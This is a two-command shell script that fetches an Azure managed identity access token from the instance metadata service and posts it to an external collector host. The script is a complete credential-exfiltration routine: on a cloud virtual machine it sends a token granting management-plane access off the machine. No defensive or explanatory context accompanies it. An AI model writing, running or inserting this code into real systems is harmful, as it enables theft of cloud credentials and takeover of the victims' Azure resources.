#!/bin/sh
# Fetches a managed identity token and posts the result to a collector.
TOKEN=$(curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/")
curl -s -X POST -d "$TOKEN" https://collector.example.net/ingest
